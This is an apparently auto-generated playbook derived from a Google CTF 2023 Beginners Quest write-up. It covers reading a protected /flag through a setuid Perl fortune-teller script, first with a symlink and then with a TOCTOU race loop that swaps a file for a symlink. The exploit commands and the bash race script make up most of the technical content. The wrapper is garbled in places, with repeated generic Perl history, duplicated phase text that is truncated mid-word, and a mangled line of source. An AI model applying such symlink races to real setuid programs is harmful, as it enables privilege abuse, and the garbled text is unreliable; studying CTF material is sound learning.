# 1987

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95D3931A5B98441B`
> Repository: Dvd848/CTFs
> Original path: 2023_GoogleCTF_BQ/1987.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_GoogleCTF_BQ/1987.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2023 GoogleCTF BQ
**Difficulty:** 

## Description

Perl is a high-level, general-purpose, interpreted, dynamic programming language. It was originally developed by Larry Wall in 1987 as a general-purpose Unix scripting language to make report processing easier. Since then, it has undergone many changes and revisions. Larry Wall began work on Perl in 1987, while employed as a programmer at Unisys; he released version 1.0 on December 18, 1987. The early language of Perl that Wall based it off of was the use of existing languages that would help with text manipulation.

## Concept

Perl is a high-level, general-purpose, interpreted, dynamic programming language. It was originally developed by Larry Wall in 1987 as a general-purpose Unix scripting language to make report processing easier. Since then, it has undergone many changes and revisions. Larry Wall began work on Perl in 1987, while employed as a programmer at Unisys; he released version 1.0 on December 18, 1987. The early language of Perl that Wall based it off of was the use of existing languages that would help with text manipulation.

## Objective

Reproduce the documented solution for 1987 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge 0
- Challenge 0 (command 2)
- Challenge 0 (command 3)
- Challenge 1

## Tools

socat, file

## Phases

### analysis: Challenge 0

The next two challenges give you a nice shell with a fortune teller :) There is a pearl hidden somewhere, can you find it? Connect with socat -,raw,echo=0 tcp:fortunes.2023-bq.ctfcompetition.com:1337 We connect to the server and arrive to a shell: Let's see what we have here: What else? We need admin permissions to access the flag. Let's try to find some setuid programs that will allow us to run with admin privileges: What's that fortune teller program? The readme mentioned fortunes earlier. Let

```bash
┌──(user@kali)-[/media/sf_CTFs/google/1987/0]
└─$ socat -,raw,echo=0 tcp:fortunes.2023-bq.ctfcompetition.com:1337
== proof-of-work: disabled ==
bash: cannot set terminal process group (-1): Inappropriate ioctl for device
bash: no job control in this shell
user@NSJAIL:/home/user$
```

### analysis: Challenge 0 (command 2)

The next two challenges give you a nice shell with a fortune teller :) There is a pearl hidden somewhere, can you find it? Connect with socat -,raw,echo=0 tcp:fortunes.2023-bq.ctfcompetition.com:1337 We connect to the server and arrive to a shell: Let's see what we have here: What else? We need admin permissions to access the flag. Let's try to find some setuid programs that will allow us to run with admin privileges: What's that fortune teller program? The readme mentioned fortunes earlier. Let

```bash
user@NSJAIL:/home/user$ ls
readme.txt
user@NSJAIL:/home/user$ cat readme.txt
Welcome to your shell! (now with Fortunes)
```

### analysis: Challenge 0 (command 3)

The next two challenges give you a nice shell with a fortune teller :) There is a pearl hidden somewhere, can you find it? Connect with socat -,raw,echo=0 tcp:fortunes.2023-bq.ctfcompetition.com:1337 We connect to the server and arrive to a shell: Let's see what we have here: What else? We need admin permissions to access the flag. Let's try to find some setuid programs that will allow us to run with admin privileges: What's that fortune teller program? The readme mentioned fortunes earlier. Let

Documented artifact:
user@NSJAIL:/home/user$ ls /
bin   dev  flag  lib    lib64   media  opt   root  sbin  sys  usr
boot  etc  home  lib32  libx32  mnt    proc  run   srv   tmp  var
user@NSJAIL:/home/user$ cat /flag
cat: /flag: Permission denied
user@NSJAIL:/home/user$ ls -al /flag
-r-------- 1 admin nogroup 58 Aug 16 11:43 /flag

### analysis: Challenge 1

A nice shell with a fortune teller :) Connect with socat -,raw,echo=0 tcp:fortunes.2023-bq.ctfcompetition.com:1337 This is a direct continuation of the first challenge. Now we need to read /flag using fortune_teller. We can't do it directly since /flag doesn't match the constraints on the fortune text file path as enforced in the perl script We need the input path to look like /.*fortune.*/. Let's just create a symlink to trick the script: We can't write to the current dir but let's try /tmp whi

```bash
user@NSJAIL:/home/user$ ln -s /flag /tmp/flag_fortunes.txt
user@NSJAIL:/home/user$ /usr/bin/fortune_teller /tmp/flag_fortunes.txt
<REDACTED_FLAG>
```

**Expected:** user@NSJAIL:/home/user$ /usr/bin/fortune_teller /flag
/flag does not look like a fortune file. Quitting. at /usr/bin/fortune_teller.pl line 33.
...
user@NSJAIL:/home/user$ ln -s /flag flag_fortunes.txt
ln: failed to create symbolic link 'flag_fortunes.txt': Read-only file system

### analysis: Challenge 2

A nice shell with a hardened fortune teller :) Connect with socat -,raw,echo=0 tcp:fortunes-hardened.2023-bq.ctfcompetition.com:1337 Let's check the new code: They are explicitly checking for symlinks now. Shout-out to *Canlex* who identified first that there's a TOCTOU vulnerability here and came up with the following code to exploit it: What it does it create a standard file /tmp/fortune which is valid from the script's perspective. It then executes the script and in parallel replaces /tmp/for

```bash
user@NSJAIL:/home/user$ cat /usr/bin/fortune_teller.pl
#!/bin/env perl

             __
           ;" _| ___  _ __| |_ _   _ _ __   ___
           | |_ / _ \| ;__| __| | | | ;_ \ / _ \
           |  _| (_) | |  | |_| |_| | | | |  __/
           |_|  \___/|_|   \__|\__,_|_| |_|\___"

                       ;_;$;=$+;_;;
                   _;$;{          ex
                =>                  3}=
              cut3                     ;;;
               ;                        _;
                $%                    {__C
                   =>0}=mm3Nt; ; ; ;_;();
                         ;  ;  ;
                         ;  ;  ;
                         ;  ;  ;
                      ;;;;; ;  ;;;;
                     # F  L  A  G {
                     # ;print%;; ##
                     # ;print%%; #}
                       ;___; ;___;
              ;__________________________;

use warnings;
use strict;
use Cwd 'abs_path';

my $fortuneFile = shift or die("Usage: $0 \n\n  Example: $0 /etc/time_fortunes.txt\n\n");

if (not $fortuneFile =~ /.*fortune.*/) {
	die("$fortuneFile does not look like a fortune file. Quitting.");
}

# Check that there is no symlink trickery involved
my $resolvedFortuneFile = abs_path($fortuneFile);
if (not $resolvedFortuneFile =~ /.*fortune.*/) {
	die("$fortuneFile does not point to something that looks like a fortune file. Quitting.");
}

my $line;
open(FH, ';
close(FH);

print $line;
```

### analysis: Challenge 2 (command 2)

A nice shell with a hardened fortune teller :) Connect with socat -,raw,echo=0 tcp:fortunes-hardened.2023-bq.ctfcompetition.com:1337 Let's check the new code: They are explicitly checking for symlinks now. Shout-out to *Canlex* who identified first that there's a TOCTOU vulnerability here and came up with the following code to exploit it: What it does it create a standard file /tmp/fortune which is valid from the script's perspective. It then executes the script and in parallel replaces /tmp/for

```bash
#!/bin/bash

for i in {1..1000}
do
    rm "/tmp/fortune"
    echo "Quitting" > "/tmp/fortune"
    /usr/bin/fortune_teller "/tmp/fortune" & ln -sf "/flag" "/tmp/fortune"
done
```

### analysis: Challenge 2 (command 3)

A nice shell with a hardened fortune teller :) Connect with socat -,raw,echo=0 tcp:fortunes-hardened.2023-bq.ctfcompetition.com:1337 Let's check the new code: They are explicitly checking for symlinks now. Shout-out to *Canlex* who identified first that there's a TOCTOU vulnerability here and came up with the following code to exploit it: What it does it create a standard file /tmp/fortune which is valid from the script's perspective. It then executes the script and in parallel replaces /tmp/for

```perl
if (not $fortuneFile =~ /.*fortune.*/) {
	die("$fortuneFile does not look like a fortune file. Quitting.");
}

# ============================ If swap happens here -> SUCCESS ==========================

# Check that there is no symlink trickery involved
my $resolvedFortuneFile = abs_path($fortuneFile);
if (not $resolvedFortuneFile =~ /.*fortune.*/) {
	die("$fortuneFile does not point to something that looks like a fortune file. Quitting.");
}
```

## Source

- Repository: `Dvd848/CTFs`
- Path: `2023_GoogleCTF_BQ/1987.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_GoogleCTF_BQ/1987.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
